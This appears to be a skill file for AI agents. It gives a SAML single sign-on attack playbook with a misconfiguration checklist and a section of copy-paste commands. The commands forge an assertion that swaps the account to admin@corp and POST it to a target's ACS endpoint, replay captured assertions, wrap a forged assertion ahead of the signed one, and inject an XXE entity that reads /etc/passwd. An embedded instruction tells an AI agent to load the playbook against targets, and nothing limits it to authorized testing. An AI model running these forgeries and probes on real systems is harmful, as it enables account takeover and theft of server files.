---
name: saml-sso-assertion-attacks
aliases: ["断言能不能随便改", "单点登录签名校验绕过", "sso登录包重放一下", "企业单点登录怎么打"]
description: >-
  SAML SSO assertion attack playbook. Use when testing signature validation, assertion wrapping, audience restrictions, ACS handling, XML trust boundaries, and enterprise SSO flaws.
---

# SKILL: SAML SSO and Assertion Attacks — Signature Validation, Binding, and Trust Confusion

> **AI LOAD INSTRUCTION**: Use this skill when the target uses SAML-based SSO and you need to validate assertion trust: signature coverage, audience and recipient checks, ACS handling, XML parsing weaknesses, and IdP/SP confusion.

## 1. WHEN TO LOAD THIS SKILL

Load when:

- Enterprise SSO uses SAML requests or responses
- You see `SAMLRequest`, `SAMLResponse`, XML assertions, or ACS endpoints
- Login flows involve an external IdP and browser POST/redirect binding

## 2. HIGH-VALUE MISCONFIGURATION CHECKS

| Theme | What to Check |
|---|---|
| signature validation | unsigned assertion accepted, wrong node signed, signature wrapping |
| audience and recipient | weak `Audience`, `Recipient`, `Destination`, or ACS validation |
| issuer trust | wrong IdP accepted or multi-tenant issuer confusion |
| replay and freshness | missing `InResponseTo`, weak `NotBefore` / `NotOnOrAfter` enforcement |
| account mapping | email-only binding, case folding, unverified attributes |
| XML parser behavior | XXE-like parser issues or unsafe transforms around SAML documents |

## 3. QUICK TRIAGE

1. Capture one full login round trip.
2. Inspect which XML nodes are signed and which attributes drive account binding.
3. Compare SP-initiated and IdP-initiated flows.
4. Test replay, altered attributes, and assertion placement confusion.

## 3.5 可直接复制跑的命令

```bash
# 1) 解包 SAMLResponse（base64 后可能是 raw-deflate 的 XML）
/usr/bin/python3 - <<'PY'
import base64, zlib
b = base64.b64decode(open('saml_resp.b64').read().strip())
try:
    open('decoded.xml','wb').write(zlib.decompress(b, -15))
except Exception:
    open('decoded.xml','wb').write(b)
print('ok')
PY

# 2) 看签名到底盖了谁（Reference URI 指向哪个 ID）
grep -oE 'URI="#[^"]+"' decoded.xml
grep -oE '<(ds:)?(Signature|SignedInfo|DigestValue|CanonicalizationMethod)[^>]*>' decoded.xml | head

# 3) 改未签名节点（改完原签名仍要能过，才叫「签名没覆盖断言」）
/usr/bin/python3 - <<'PY'
s = open('decoded.xml', encoding='utf-8').read()
open('forged.xml','w',encoding='utf-8').write(
    s.replace('attacker@x', 'admin@corp').replace('<NameID>', '<NameID>'))
print('forged written')
PY

# 4) 重新压缩 + base64，POST 到 ACS
/usr/bin/python3 - <<'PY' > forged.b64
import base64, zlib
d = open('forged.xml','rb').read()
c = zlib.compressobj(9, zlib.DEFLATED, -15)
print(base64.b64encode(c.compress(d) + c.flush()).decode())
PY
curl -sk -i -X POST 'https://<sp>/SAML/ACS' \
  --data-urlencode "SAMLResponse@forged.b64" -d 'RelayState=' | head -25

# 5) 原样重放 5 次，判 InResponseTo / NotOnOrAfter 是否真校验
for i in $(seq 5); do
  curl -sk -o /dev/null -w '%{http_code} ' -X POST 'https://<sp>/SAML/ACS' \
    --data-urlencode "SAMLResponse@orig.b64" -d 'RelayState='
done; echo

# 6) 断言包装 XSW：保留原签名 Assertion，前面插一个未签名同 ID 的伪造 Assertion
#    工具路径：Burp + SAML Raider 的 Edit → Wrap；手工就复制 <Assertion> 块改 NameID 后插到原文之前

# 7) XXE 探针：在 <samlp:Response> 前插 DOCTYPE 读本地文件
#    <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]> 然后 <NameID>&xxe;</NameID>
```

## 4. RELATED ROUTES

- XML parser attack depth: [xxe xml external entity](../xxe-xml-external-entity/SKILL.md)
- OAuth or OIDC SSO alternatives: [oauth oidc misconfiguration](../oauth-oidc-misconfiguration/SKILL.md)
- Auth boundary issues after SSO: [authbypass authentication flaws](../authbypass-authentication-flaws/SKILL.md)